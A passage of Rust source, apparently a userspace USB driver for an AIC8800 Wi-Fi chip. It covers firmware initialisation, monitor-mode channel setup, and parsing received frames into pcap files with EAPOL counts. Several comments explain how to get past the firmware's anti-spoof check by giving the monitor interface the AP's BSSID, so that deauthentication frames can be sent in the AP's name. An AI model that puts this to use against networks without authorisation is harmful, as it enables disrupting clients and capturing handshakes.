    fn acknowledged(self) -> bool { (self.status & 0x8) != 0 }
}

/// Paquete USB de un URB en `off` (misma geometría que `RxFrames`): devuelve
/// (slice del paquete, avance). Lo usan las rutas CFM/control, que antes solo
/// miraban el primer paquete del URB (un DATA delante del CFM lo tapaba).
/// Devuelve None con <4 B restantes, `pkt_len==0` o paquete truncado.
fn urb_packet_at(buf: &[u8], off: usize) -> Option<(&[u8], usize)> {
    if off + 4 > buf.len() { return None; }
    let pl = u16::from_le_bytes([buf[off], buf[off + 1]]) as usize;
    if pl == 0 { return None; }
    let adv = if (buf[off + 2] & 0x10) == 0x10 {
        4 + ((pl + 3) & !3)
    } else {
        RX_HRL + pl
    };
    if off + adv > buf.len() { return None; }
    Some((&buf[off..off + adv], adv))
}

fn parse_aic_tx_cfm(buf: &[u8]) -> Option<AicTxCfm> {
    if buf.len() < 12 || buf[2] & 0x7f != AIC_USB_TYPE_DATA_CFM { return None; }
    let pkt_len = u16::from_le_bytes([buf[0], buf[1]]) as usize;
    if pkt_len < 8 || 4usize.checked_add(pkt_len)? > buf.len() { return None; }
    Some(AicTxCfm {
        status: u32::from_le_bytes([buf[4], buf[5], buf[6], buf[7]]),
        used_idx: u32::from_le_bytes([buf[8], buf[9], buf[10], buf[11]]),
    })
}

fn send_aic_data(h: &DeviceHandle<Context>, packet: &[u8], wait_cfm: bool)
    -> Result<Option<AicTxCfm>, String> {
    let ep = ep_data_out();
    match h.write_bulk(ep, packet, Duration::from_millis(1500)) {
        Ok(n) if n == packet.len() => {}
        Ok(n) => return Err(format!("AIC TX short write: {n}/{}", packet.len())),
        Err(e) => return Err(format!("AIC TX write ERR EP{ep:#04x}: {e:?}")),
    }
    let mps = EP_DATA_OUT_MAX_PACKET.load(Ordering::Relaxed);
    if needs_zero_packet(packet.len(), mps) {
        match h.write_bulk(ep, &[], Duration::from_millis(500)) {
            Ok(0) => {}
            Ok(n) => return Err(format!("AIC TX unexpected ZLP write length: {n}")),
            Err(e) => return Err(format!("AIC TX ZLP ERR EP{ep:#04x}: {e:?}")),
        }
    }
    // Linux `aicwf_process_rxframes`: `USB_TYPE_CFG_DATA_CFM=0x12`, params en `msg+4`.
    // No confundir con IPC `USB_TYPE_CFG_CMD_RSP=0x11` ni con USB completion.
    // Solo se espera CFM si el frame lo pidio (`status_desc_addr` bit31).
    if !wait_cfm {
        return Ok(None);
    }
    let dl = Instant::now() + Duration::from_millis(500);
    let mut cfm_buf = vec![0u8; 4096];
    while Instant::now() < dl {
        match h.read_bulk(ep_in(), &mut cfm_buf, Duration::from_millis(100)) {
            Ok(n) => {
                if std::env::var("AIC_DEBUG_EP81").is_ok() {
                    println!("AIC_TX_EP81 raw n={n} {}", hex_str(&cfm_buf[..n.min(32)]));
                }
                // Recorrer TODOS los paquetes del URB: el CFM puede no ser el
                // primero (DATA agregado delante).
                let mut off = 0usize;
                while let Some((pkt, adv)) = urb_packet_at(&cfm_buf[..n], off) {
                    if let Some(cfm) = parse_aic_tx_cfm(pkt) { return Ok(Some(cfm)); }
                    off += adv;
                }
            }
            Err(_) => {}
        }
    }
    Ok(None)
}

fn hex_str(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect::<Vec<_>>().join("")
}

fn hex_exact(s: &str, n: usize) -> Option<Vec<u8>> {
    let clean: String = s
        .chars()
        .filter(|c| !matches!(c, ':' | '-' | ' ' | '\t' | '\r' | '\n'))
        .collect();
    if clean.len() != n * 2 || !clean.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    (0..n)
        .map(|i| u8::from_str_radix(&clean[i * 2..i * 2 + 2], 16).ok())
        .collect()
}

fn parse_cfg_cfm(buf: &[u8]) -> Option<(u16, Vec<u8>)> {
    if buf.len() < 16 || buf[2] & 0x7f != 0x11 {
        return None;
    }
    let id = u16::from_le_bytes([buf[4], buf[5]]);
    let param_len = u16::from_le_bytes([buf[10], buf[11]]) as usize;
    let end = 16usize.checked_add(param_len)?;
    if end > buf.len() {
        return None;
    }
    Some((id, buf[16..end].to_vec()))
}

fn read_m(h: &DeviceHandle<Context>, buf: &mut [u8], timeout: Duration) -> Option<(u16, Vec<u8>)> {
    let n = h.read_bulk(ep_in(), buf, timeout).ok()?;
    // Recorrer todos los paquetes del URB (el CFM IPC puede ir tras un DATA).
    let mut off = 0usize;
    while let Some((pkt, adv)) = urb_packet_at(&buf[..n], off) {
        if let Some(c) = parse_cfg_cfm(pkt) { return Some(c); }
        off += adv;
    }
    None
}

#[allow(clippy::too_many_arguments)]
fn send_c(h: &DeviceHandle<Context>, buf: &mut [u8], name: &str, id: u16, dest: u16,
       params: &[u8], want: u16, ms: u64) -> Option<Vec<u8>> {
    let msg = build_msg(id, dest, DRV_TASK_ID, params);
    match h.write_bulk(ep_out(), &msg, Duration::from_millis(1500)) {
        Ok(n) if n == msg.len() => {},
        Ok(n) => {
            println!("{name}: short write: {n}/{} bytes", msg.len());
            return None;
        }
        Err(e) => { println!("{name}: write ERR: {:?}", e); return None; }
    }
    if needs_zero_packet(msg.len(), EP_OUT_MAX_PACKET.load(Ordering::Relaxed)) {
        match h.write_bulk(ep_out(), &[], Duration::from_millis(500)) {
            Ok(0) => {}
            Ok(n) => {
                println!("{name}: unexpected ZLP write length: {n}");
                return None;
            }
            Err(e) => {
                println!("{name}: ZLP write ERR: {:?}", e);
                return None;
            }
        }
    }
    let dl = Instant::now() + Duration::from_millis(ms);
    while Instant::now() < dl {
        match read_m(h, buf, Duration::from_millis(250)) {
            Some((rid, p)) => {
                let t = if rid == want { "OK" } else { "--" };
                println!("{name}: [{t}] id={rid} len={} {}", p.len(), hex_str(&p[..p.len().min(32)]));
                if rid == want { return Some(p); }
            }
            None => continue,
        }
    }
    println!("{name}: CFM not gotten (expected id={want})");
    None
}

fn build_bcn_req(bcn_ptr: u32, bcn_len: u16, tim_oft: u16, tim_len: u8, inst_nbr: u8, csa_oft: [u8; 2]) -> Vec<u8> {
    let mut sp = Vec::new();
    sp.extend_from_slice(&bcn_ptr.to_le_bytes());
    sp.extend_from_slice(&bcn_len.to_le_bytes());
    sp.extend_from_slice(&tim_oft.to_le_bytes());
    sp.push(tim_len);
    sp.push(inst_nbr);
    sp.extend_from_slice(&csa_oft);
    sp
}

// struct me_config_req (lmac_msg.h:1934, sin __packed; bool_l = 1 B en
// ARM/linux con CONFIG_RWNX_TL4 off). Layout C natural, 112 B:
//   ht_cap@0 (32) | vht_cap@32 (12) | he_cap@44 (56) | tx_lft@100 |
//   phy_bw_max@102 | ht_supp@103 vht_supp@104 he_supp@105 he_ul_on@106
//   ps_on@107 ant_div_on@108 dpsm@109 | pad 110..112.
// Valores replicados de rwnx_send_me_config_req (aic_rwnx_msg_tx.c:3004) con
// rwnx_mod_params por defecto (aic_rwnx_mod_params.c) y chipid D81 (nss=1):
//   HT: cap 0x0963 (LDPC|20/40|SGI20|SGI40|RXSTBC1|AMSDU), ampdu 0x1f,
//       mcs rx_mask ff,0,0,0,01 (MCS32), rx_highest 150, tx_params 1.
//   VHT: cap 0x03997131 (MaxAMPDU7|MU_BFMR|MU_BFMEE|BFMEE sts3|SG80|RXSTBC1|
//       LDPC|AMSDU), mcs_map 0xfffe, rx/tx_highest 390.
//   HE: mac_cap2 0x02 (ALL_ACK), phy 06 e0 2b 58 0d c0 cf 00 02 30 00,
//       mcs 80=0xfffe, 160/80+80=0xffff, ppe 38 1c c7 01, he_supp=true.
//   tx_lft=1000 (RWNX_TX_LIFETIME_MS), phy_bw_max=2 (80 MHz), he_ul_on=0,
//   ps_on=1, ant_div_on=1, dpsm=0.
fn build_me_config_params() -> Vec<u8> {
    let mut p = vec![0u8; 112];
    // ht_cap @0
    p[0..2].copy_from_slice(&0x0963u16.to_le_bytes());
    p[2] = 0x1f;
    p[3..19].copy_from_slice(&[
        0xff, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x96, 0x00, 0x01, 0x00, 0x00, 0x00,
    ]);
    // vht_cap @32
    p[32..36].copy_from_slice(&0x0399_7131u32.to_le_bytes());
    p[36..38].copy_from_slice(&0xfffeu16.to_le_bytes()); // rx_mcs_map
    p[38..40].copy_from_slice(&390u16.to_le_bytes());    // rx_highest
    p[40..42].copy_from_slice(&0xfffeu16.to_le_bytes()); // tx_mcs_map
    p[42..44].copy_from_slice(&390u16.to_le_bytes());    // tx_highest
    // he_cap @44
    p[46] = 0x02; // mac_cap_info[2] ALL_ACK
    p[50..61].copy_from_slice(&[0x06, 0xe0, 0x2b, 0x58, 0x0d, 0xc0, 0xcf, 0x00, 0x02, 0x30, 0x00]);
    // mcs_supp @62
    for (i, v) in [0xfffeu16, 0xfffe, 0xffff, 0xffff, 0xffff, 0xffff].iter().enumerate() {
        p[62 + i * 2..64 + i * 2].copy_from_slice(&v.to_le_bytes());
    }
    // ppe_thres @74 (25 B)
    p[74..78].copy_from_slice(&[0x38, 0x1c, 0xc7, 0x01]);
    // flags @100..110
    p[100..102].copy_from_slice(&1000u16.to_le_bytes()); // tx_lft
    p[102] = 2; // phy_bw_max = PHY_CHNL_BW_80
    p[103] = 1; // ht_supp
    p[104] = 1; // vht_supp
    p[105] = 1; // he_supp
    p[106] = 0; // he_ul_on
    p[107] = 1; // ps_on
    p[108] = 1; // ant_div_on
    p[109] = 0; // dpsm
    p
}

// struct me_chan_config_req (lmac_msg.h:1963): mac_chan_def[14] @0 (stride 6:
// freq u16, band, flags, tx_power s8, pad), mac_chan_def[28] @84 (168 B),
// chan2G4_cnt@252, chan5G_cnt@253 -> 254 B. Lista = rwnx_2ghz_channels[..14]
// y rwnx_5ghz_channels[..25] (aic_rwnx_main.c:221/254, n_channels excluye los
// canales extra de medida). Sin la lista el MLME no tiene canales para
// autenticar/asociar tras MM_RESET (SM_CONNECT_CFM ok y 0 IND, cont.153).
fn build_me_chan_config_params() -> Vec<u8> {
    const CH2G: [u16; 14] = [
        2412, 2417, 2422, 2427, 2432, 2437, 2442, 2447, 2452, 2457, 2462, 2467, 2472, 2484,
    ];
    const CH5G: [u16; 25] = [
        5180, 5200, 5220, 5240, 5260, 5280, 5300, 5320,
        5500, 5520, 5540, 5560, 5580, 5600, 5620, 5640,
        5660, 5680, 5700, 5720, 5745, 5765, 5785, 5805, 5825,
    ];
    let mut p = vec![0u8; 254];
    // tx_power = chan_to_fw_pwr(CHAN.max_power=30) con CONFIG_POWER_LIMIT=n
    // (aic_rwnx_msg_tx.c:157/3193): el valor real es 30, no 20.
    for (i, f) in CH2G.iter().enumerate() {
        let o = i * 6;
        p[o..o + 2].copy_from_slice(&f.to_le_bytes());
        p[o + 2] = 0;  // band 2.4G
        p[o + 3] = 0;  // flags (CONFIG_RADAR_OR_IR_DETECT=n)
        p[o + 4] = 30; // tx_power dBm
    }
    for (i, f) in CH5G.iter().enumerate() {
        let o = 84 + i * 6;
        p[o..o + 2].copy_from_slice(&f.to_le_bytes());
        p[o + 2] = 1;  // band 5G
        p[o + 3] = 0;
        p[o + 4] = 30;
    }
    p[252] = CH2G.len() as u8;
    p[253] = CH5G.len() as u8;
    p
}

// mm_set_rf_calib_req v1 (D80/D81 class, aic_rwnx_msg_tx.c:1426-1466).
// Sin esto el firmware acepta SM_CONNECT pero no TX auth (hipótesis cont.154).
fn build_rf_calib_params() -> Vec<u8> {
    let mut p = vec![0u8; 22];
    p[0..4].copy_from_slice(&0x0f8fu32.to_le_bytes());      // cal_cfg_24g
    p[4..8].copy_from_slice(&0x0f0fu32.to_le_bytes());      // cal_cfg_5g
    p[8..12].copy_from_slice(&0x0c34_c008u32.to_le_bytes()); // param_alpha
    p[12..16].copy_from_slice(&0u32.to_le_bytes());          // bt_calib_en
    p[16..20].copy_from_slice(&0x0026_4203u32.to_le_bytes()); // bt_calib_param
    p[20] = 0; // xtal_cap
    p[21] = 0; // xtal_cap_fine
    p
}

// txpwr_lvl_conf_v3_t con los valores de `aic_userconfig_8800d80.txt`
// (Linux D80/D81; sobrescriben los defaults C de rwnx_platform.c).
// mm_set_txpwr_lvl_req = union {v1,v2,v3,v4}: el mayor es v4 (95 B). Linux
// asigna sizeof(struct mm_set_txpwr_lvl_req) a cero (kzalloc) y copia los
// 69 B de v3 al inicio -> payload de 95 B con 26 B a cero al final.
fn build_txpwr_lvl_v3_params() -> Vec<u8> {
    fn s8(v: i8) -> u8 { v as u8 }
    let mut p = Vec::with_capacity(95);
    p.push(1); // enable
    // pwrlvl_11b_11ag_2g4[12]: 1M..18M=18, 24M=16, 36M=16, 48M=15, 54M=15
    p.extend_from_slice(&[18,18,18,18,18,18,18,18,16,16,15,15].map(s8));
    // pwrlvl_11n_11ac_2g4[10]: MCS0..MCS3=18, 4..5=16, 6..7=15, 8..9=14
    p.extend_from_slice(&[18,18,18,18,16,16,15,15,14,14].map(s8));
    // pwrlvl_11ax_2g4[12]: MCS0..3=18, 4..5=16, 6..7=15, 8..9=14, 10..11=13
    p.extend_from_slice(&[18,18,18,18,16,16,15,15,14,14,13,13].map(s8));
    // pwrlvl_11a_5g[12]: 4 N/A (0x80) + 6M..18M=18, 24M=16, 36M=16, 48M=15, 54M=15
    p.extend_from_slice(&[s8(-128),s8(-128),s8(-128),s8(-128),18,18,18,18,16,16,15,15]);
    // pwrlvl_11n_11ac_5g[10]: MCS0..3=18, 4..5=16, 6..7=15, 8..9=14
    p.extend_from_slice(&[18,18,18,18,16,16,15,15,14,14].map(s8));
    // pwrlvl_11ax_5g[12]: MCS0..3=18, 4..5=16, 6..7=14, 8..9=13, 10..11=12
    p.extend_from_slice(&[18,18,18,18,16,16,14,14,13,13,12,12].map(s8));
    p.resize(95, 0); // padding union v4 (rwnx_msg_zalloc)
    p
}

// struct mm_start_req (lmac_msg.h:559): phy_cfg (u32 parameters[16]) 64 B +
// uapsd_timeout u32 @64 + lp_clk_accuracy u16 @68 = 70 B. Linux copia
// rwnx_hw->phy.cfg, que nunca se rellena (rwnx_set_rf_params esta #if 0 en
// rwnx_mod_params.c) -> 64 bytes a cero. uapsd_timeout=300, lp_clk_ppm=20.
fn build_start_params() -> Vec<u8> {
    let mut p = vec![0u8; 70];
    p[64..68].copy_from_slice(&300u32.to_le_bytes());
    p[68..70].copy_from_slice(&20u16.to_le_bytes());
    p
}

// struct mm_set_coex_req (lmac_msg.h:1247) con alineación C: 5 u8 @0..5,
// pad @5..8, u32 coex_timeslot[2] @8..16 = 16 B. rwnx_send_coex_req(0,1):
// bt_on=1, disable_coexnull=0, enable_nullcts=1.
fn build_coex_params() -> Vec<u8> {
    vec![1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]
}

// Canales del scan vendor (aic_boot.pcap): 14 x 2.4G + 25 x 5G.
const SCAN_CHANS_39: [u16; 39] = [
    2412, 2417, 2422, 2427, 2432, 2437, 2442, 2447, 2452, 2457, 2462, 2467, 2472, 2484,
    5180, 5200, 5220, 5240, 5260, 5280, 5300, 5320, 5500, 5520, 5540, 5560, 5580, 5600,
    5620, 5640, 5660, 5680, 5700, 5720, 5740, 5760, 5785, 5805, 5825,
];

// struct scanu_start_req (lmac_msg.h:1796) = 376 B (alineación C): chan[64] @0
// stride 6 (freq u16, band, flags, tx_power s8, pad), ssid[16] @384? No: el
// vendor manda 376 B con 39 canales @0..234, ssid[0] @252 (len u8 + 32 B),
// bssid @352 (wildcard), add_ies @358, add_ie_len @362, vif_idx @366,
// chan_cnt @367, ssid_cnt @368, no_cck @369, duration @372. Verificado contra
// aic_boot.pcap y logs sm (RESULT_IND freq@4 band@6 bssid@22 IEs@48).
fn build_scanu_39ch_params(vif: u8) -> Vec<u8> {
    let mut sp = vec![0u8; 376];
    for (i, f) in SCAN_CHANS_39.iter().enumerate() {
        let o = i * 6;
        sp[o..o + 2].copy_from_slice(&f.to_le_bytes());
        sp[o + 2] = if *f > 3000 { 1 } else { 0 };
        sp[o + 4] = 20; // 0x14, como el vendor
    }
    sp[252] = 0; // ssid[0].length = 0 (wildcard)
    sp[352..358].copy_from_slice(&[0xffu8; 6]);
    sp[366] = vif;
    sp[367] = SCAN_CHANS_39.len() as u8;
    sp[368] = 1; // ssid_cnt
    sp[369] = 0; // no_cck
    // duration @372 = 0 (vendor)
    sp
}

/// Inicializa el LMAC/RF como el driver Linux D80/D81 (rwnx_cfg80211_init →
/// rwnx_ic_system_init → stack_start → get_fw_version → ic_rf_init
/// (txpwr_lvl_v3 → rf_calib) → get_mac_addr → reset → version → me_config →
/// me_chan_config) y la apertura de la primera vif (rwnx_open: MM_START →
/// coex). Devuelve la MAC real del chip (MM_GET_MAC_ADDR) o STA_M si el
/// firmware no la expone.
fn init_mlme_k(h: &DeviceHandle<Context>, buf: &mut [u8]) -> Option<[u8; 6]> {
    // 1) rwnx_ic_system_init: userconfig ya cargado en host; stack_start
    //    [on=1, efuse_valid=0, set_vendor_info=CO_BIT(5)=0x20, fwtrace=0].
    let Some(_) = send_c(h, buf, "MM_SET_STACK_START", MM_SET_STACK_START_REQ, TASK_MM,
        &[1, 0, 0x20, 0], MM_SET_STACK_START_CFM, 1200) else { return None; };

    // 2) rwnx_send_get_fw_version_req (REQ sizeof(u8) a cero; CFM 64 B).
    let Some(fw) = send_c(h, buf, "MM_GET_FW_VERSION", MM_GET_FW_VERSION_REQ, TASK_MM,
        &[0], MM_GET_FW_VERSION_CFM, 1500) else { return None; };
    if let Some(&len) = fw.first() {
        let l = (len as usize).min(63).min(fw.len().saturating_sub(1));
        if l > 0 {
            println!("  fw_version={:?}", String::from_utf8_lossy(&fw[1..1 + l]));
        }
    }

    // 3) rwnx_ic_rf_init → aicwf_set_rf_config_8800d80: txpwr_lvl_v3 (enable=1),
    //    txpwr_lvl_adj y txpwr_ofst2x se saltan (enable=0), rf_calib v1.
    let txpwr = build_txpwr_lvl_v3_params();
    if send_c(h, buf, "MM_SET_TXPWR_IDX_LVL", MM_SET_TXPWR_IDX_LVL_REQ, TASK_MM,
        &txpwr, MM_SET_TXPWR_IDX_LVL_CFM, 1500).is_none() { return None; }
    let rf = build_rf_calib_params();
    if send_c(h, buf, "MM_SET_RF_CALIB", MM_SET_RF_CALIB_REQ, TASK_MM,
        &rf, MM_SET_RF_CALIB_CFM, 2000).is_none() { return None; }

    // 4) rwnx_send_get_macaddr_req: REQ struct { u32 get } = [1,0,0,0];
    //    CFM 6 B mac_addr; Linux la usa si los 4 primeros bytes no son cero.
    let mac = send_c(h, buf, "MM_GET_MAC_ADDR", MM_GET_MAC_ADDR_REQ, TASK_MM,
        &[1, 0, 0, 0], MM_GET_MAC_ADDR_CFM, 1500)
        .and_then(|p| {
            if p.len() >= 6 && (p[0] | p[1] | p[2] | p[3]) != 0 {
                let mut m = [0u8; 6];
                m.copy_from_slice(&p[0..6]);
                Some(m)
            } else {
                None
            }
        })
        .unwrap_or(STA_M);

    // 5) Reset + version (rwnx_cfg80211_init tras get_mac).
    if send_c(h, buf, "MM_RESET", MM_RESET_REQ, TASK_MM, &[],
        MM_RESET_CFM, 800).is_none() { return None; }
    if send_c(h, buf, "MM_VERSION", MM_VERSION_REQ, TASK_MM, &[],
        MM_VERSION_CFM, 1200).is_none() { return None; }

    // 6) ME_CONFIG + ME_CHAN_CONFIG (chipid D81/D80 en la lista de Linux).
    let me_cfg = build_me_config_params();
    if send_c(h, buf, "ME_CONFIG", ME_CONFIG_REQ, TASK_ME, &me_cfg,
        ME_CONFIG_CFM, 1200).is_none() { return None; }
    let me_chan = build_me_chan_config_params();
    if send_c(h, buf, "ME_CHAN_CONFIG", ME_CHAN_CONFIG_REQ, TASK_ME, &me_chan,
        ME_CHAN_CONFIG_CFM, 1200).is_none() { return None; }

    // 7) rwnx_open (primera vif): MM_START (phy_cfg a cero) → coex(0,1).
    let sp = build_start_params();
    if send_c(h, buf, "MM_START", MM_START_REQ, TASK_MM, &sp,
        MM_START_CFM, 1500).is_none() { return None; }
    let coex = build_coex_params();
    if send_c(h, buf, "MM_SET_COEX", MM_SET_COEX_REQ, TASK_MM, &coex,
        MM_SET_COEX_CFM, 1200).is_none() { return None; }
    Some(mac)
}

fn add_if_k(h: &DeviceHandle<Context>, buf: &mut [u8], vif_type: u8,
            mac: [u8; 6], label: &str) -> Option<u8> {
    let mut ifp = vec![vif_type];
    ifp.extend_from_slice(&mac);
    ifp.push(0);
    let p = send_c(h, buf, label, MM_ADD_IF_REQ, TASK_MM, &ifp, MM_ADD_IF_CFM, 1000)?;
    let status = *p.first().unwrap_or(&0xff);
    let vif = *p.get(1).unwrap_or(&0xff);
    println!("  ADD_IF({vif_type}) status={status} inst_nbr={vif}");
    Some(vif)
}

/// Init MLME exacto al driver Linux + ADD_IF. Si `mac_override` es Some se usa
/// esa MAC (monitor/deauth con MAC concreta); si es None usa la MAC real del
/// chip (MM_GET_MAC_ADDR). Devuelve (vif, mac_real_chip).
fn bring_up_mac(h: &DeviceHandle<Context>, buf: &mut [u8], vif_type: u8,
                mac_override: Option<[u8; 6]>, label: &str) -> Option<(u8, [u8; 6])> {
    let chip_mac = init_mlme_k(h, buf)?;
    let mac = mac_override.unwrap_or(chip_mac);
    let vif = add_if_k(h, buf, vif_type, mac, label)?;
    Some((vif, chip_mac))
}

fn bring_up_k(h: &DeviceHandle<Context>, buf: &mut [u8], vif_type: u8,
              mac: [u8; 6], label: &str) -> Option<u8> {
    bring_up_mac(h, buf, vif_type, Some(mac), label).map(|(v, _)| v)
}

fn bring_up(h: &DeviceHandle<Context>, buf: &mut [u8]) -> Option<u8> {
    bring_up_mac(h, buf, VIF_STA, None, "MM_ADD_IF").map(|(v, _)| v)
}

fn build_monitor_params(freq: u16) -> Vec<u8> {
    let band: u8 = if freq > 3000 { 1 } else { 0 };
    let mut mp = Vec::with_capacity(13);
    mp.push(band);
    mp.push(0);
    mp.extend_from_slice(&freq.to_le_bytes());
    mp.extend_from_slice(&freq.to_le_bytes());
    mp.extend_from_slice(&0u16.to_le_bytes());
    mp.push(20);
    mp.push(0);
    mp.push(1);
    mp.push(0);
    // auto_reply (struct me_config_monitor_req, lmac_msg.h:2346): el firmware
    // ACKea al instante las tramas unicast cuya DA coincide con la MAC de la
    // vif.required para que el AP marque al STA como autenticado tras el
    // AuthResp (sin esto el AP retransmite el AuthResp y descarta el
    // AssocReq en silencio — medido con testigo RT3070, cont.125).
    // TEMP cont.125: auto_reply=1 fijo para verificar propagación/env.
    mp.push(1);
    mp
}

fn start_monitor_vif(h: &DeviceHandle<Context>, buf: &mut [u8]) -> Option<u8> {
    start_monitor_vif_mac(h, buf, MON_M)
}

/// Crea el vif monitor con una MAC concreta. Si la MAC del vif coincide con la
/// SA del frame, el firmware lo acepta (el anti-spoof compara SA con la MAC del
/// vif). Para deauth de-AP: vif MAC = BSSID del AP.
fn start_monitor_vif_mac(h: &DeviceHandle<Context>, buf: &mut [u8], mac: [u8; 6]) -> Option<u8> {
    let Some(v) = bring_up_k(h, buf, VIF_MON, mac, "MM_ADD_IF(monitor)") else {
        println!("cannot create monitor vif");
        return None;
    };
    Some(v)
}

fn set_monitor_channel(h: &DeviceHandle<Context>, buf: &mut [u8], freq: u16) -> bool {
    // 1.0.109: reintentos con timeout creciente. Medido 2026-12-11: el
    // salto 2.4→5 GHz no obtuvo CFM en 1.5 s y la sesión monmulti se
    // abortaba en la 1ª frecuencia (medición de clientes 1/8 canales).
    for attempt in 0..3 {
        let ms = if attempt == 0 { 1500 } else { 2500 };
        if let Some(p) = send_c(
            h,
            buf,
            "ME_MONITOR",
            ME_CONFIG_MONITOR_REQ,
            TASK_ME,
            &build_monitor_params(freq),
            ME_CONFIG_MONITOR_REQ + 1,
            ms,
        ) {
            println!("  idx={} chan={}", p.first().copied().unwrap_or(0xff),
                 hex_str(&p[1.min(p.len())..p.len().min(11)]));
            return true;
        }
        if attempt < 2 {
            std::thread::sleep(Duration::from_millis(300));
        }
    }
    false
}

fn pcap_global_header() -> [u8; 24] {
    let mut h = [0u8; 24];
    h[0..4].copy_from_slice(&0xa1b2c3d4u32.to_le_bytes());
    h[4..6].copy_from_slice(&2u16.to_le_bytes());
    h[6..8].copy_from_slice(&4u16.to_le_bytes());
    h[16..20].copy_from_slice(&65535u32.to_le_bytes());
    h[20..24].copy_from_slice(&105u32.to_le_bytes());
    h
}

fn pcap_pkt_header(len: usize) -> [u8; 16] {
    let mut h = [0u8; 16];
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default();
    h[0..4].copy_from_slice(&(now.as_secs() as u32).to_le_bytes());
    h[4..8].copy_from_slice(&(now.subsec_micros()).to_le_bytes());
    h[8..12].copy_from_slice(&(len as u32).to_le_bytes());
    h[12..16].copy_from_slice(&(len as u32).to_le_bytes());
    h
}

fn monitor_listen(h: &DeviceHandle<Context>, v: u8, freq: u16, secs: u64, pcap: &mut Option<std::fs::File>) -> usize {
    let band: u8 = if freq > 3000 { 1 } else { 0 };
    println!("monitor vif={v} freq={freq} band={band}: listening {secs}s...");
    let mut db = vec![0u8; RX_URB_BUF];
    let dl = Instant::now() + Duration::from_secs(secs);
    let (mut t, mut mg, mut da, mut ct, mut ep) = (0usize, 0usize, 0usize, 0usize, 0usize);
    let mut bss: Vec<[u8; 6]> = Vec::new();
    let mut sh = 0usize;
    let (mut urbs, mut max_per_urb, mut cfg, mut short, mut truncated) = (0u32, 0usize, 0u32, 0u32, 0u32);
    while Instant::now() < dl {
        let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
            Ok(n) => n,
            Err(_) => continue,
        };
        urbs += 1;
        let mut per_urb = 0usize;
        let mut it = rx_frames(&db, n);
        for (rf, f) in it.by_ref() {
            per_urb += 1;
            if let Some(pf) = pcap.as_mut() {
                use std::io::Write as _;
                let _ = pf.write_all(&pcap_pkt_header(f.len()));
                let _ = pf.write_all(f);
            }
            let fc = rf.fc;
            let ft = (fc >> 2) & 3;
            let st = (fc >> 4) & 0xf;
            let ri = rf.rssi;
            t += 1;
            match ft { 0 => mg += 1, 1 => ct += 1, 2 => da += 1, _ => {} }
            if ft == 2 && f.windows(2).take(44).any(|w| w == [0x88, 0x8e]) { ep += 1; }
            let bssid = rf.a3;
            if ft == 0 && (st == 8 || st == 5) && !bss.contains(&bssid) {
                bss.push(bssid);
            }
            if sh < 12 {
                sh += 1;
                let ssid = if ft == 0 && (st == 8 || st == 5) { parse_beac(f).0 } else { String::new() };
                println!("  #{t}: fc=0x{fc:04x} t={ft}/{st} len={} rssi={ri} a1={} a2={} a3={} ssid={:?}",
                    rf.len, mac_str(&rf.a1), mac_str(&rf.a2), mac_str(&rf.a3), ssid);
            }
        }
        cfg += it.cfg;
        short += it.short;
        truncated += it.truncated;
        max_per_urb = max_per_urb.max(per_urb);
    }
    println!("\nmonitor: total={t} mgmt={mg} data={da} ctrl={ct} eapol={ep}");
    println!("AIC_RX_URBS urbs={urbs} max_per_urb={max_per_urb} cfg={cfg} short={short} truncated={truncated}");
    println!("BSSIDs seen ({}):", bss.len());
    for b in &bss { println!("  {}", mac_str(b)); }
    println!("monitor: channel {freq} MHz frames={t}");
    t
}

struct RxFrame {
    fc: u16,
    a1: [u8; 6],
    a2: [u8; 6],
    a3: [u8; 6],
    len: usize,
    rssi: i8,
}

/// Recorre TODAS las tramas de un URB RX, en paridad con
/// `aicwf_process_rxframes` (`aicwf_txrxif.c`, rama CONFIG_USB_RX_AGGR): un URB
/// agregado lleva varias tramas USB, cada una con cabecera de 4 B
/// (`u16 pkt_len`, `u8 type`, `u8 flags`) seguida del payload.
/// - Data (`type & USB_TYPE_CFG == 0`): avance `pkt_len + RX_HWHRD_LEN` (sin
///   redondeo en la rama USB agregada).
/// - Config/CMD_RSP/PRINT (`type & 0x10`): avance `4 + roundup(pkt_len, 4)`.
///
/// Termina cuando `pkt_len == 0` (padding final del URB) o cuando el siguiente
/// paquete no cabe entero en lo recibido (`truncated`). Antes se parseaba solo
/// la primera trama de cada URB y se perdía el resto.
struct RxFrames<'a> {
    db: &'a [u8],
    off: usize,
    n: usize,
    cfg: u32,
    /// Tramas 802.11 de menos de 24 B (ACK/CTS): se saltan, no son datos.
    short: u32,
    truncated: u32,
}

impl<'a> RxFrames<'a> {
    fn new(db: &'a [u8], n: usize) -> Self {
        Self { db, off: 0, n: n.min(db.len()), cfg: 0, short: 0, truncated: 0 }
    }
}

impl<'a> Iterator for RxFrames<'a> {
    type Item = (RxFrame, &'a [u8]);

    fn next(&mut self) -> Option<Self::Item> {
        loop {
            // Cabecera USB mínima = 4 B (len+type+flags): con menos bytes no
            // se puede ni leer el tipo sin salirse de lo recibido (antes se
            // leía db[off+2] con solo 2 garantizados; revisión 2026-12-10).
            if self.off + 4 > self.n {
                if self.off + 2 <= self.n && self.off < self.n {
                    let pl = u16::from_le_bytes([self.db[self.off], self.db[self.off + 1]]) as usize;
                    if pl > 0 { self.truncated += 1; }
                }
                self.off = self.n;
                return None;
            }
            let pl = u16::from_le_bytes([self.db[self.off], self.db[self.off + 1]]) as usize;
            if pl == 0 {
                return None;
            }
            if (self.db[self.off + 2] & 0x10) == 0x10 {
                let adv = 4 + ((pl + 3) & !3);
                if self.off + adv > self.n {
                    self.truncated += 1;
                    self.off = self.n;
                    return None;
                }
                self.cfg += 1;
                self.off += adv;
                continue;
            }
            let adv = RX_HRL + pl;
            if self.off + adv > self.n {
                self.truncated += 1;
                self.off = self.n;
                return None;
            }
            let start = self.off;
            self.off += adv;
            if pl < 24 {
                self.short += 1;
                continue;
            }
            let f = &self.db[start + RX_HRL..start + adv];
            let fc = u16::from_le_bytes([f[0], f[1]]);
            let r = self.db[start + 14] as i8;
            let rssi = if r != -128 && r != 0 { r } else { self.db[start + 18] as i8 };
            return Some((
                RxFrame {
                    fc,
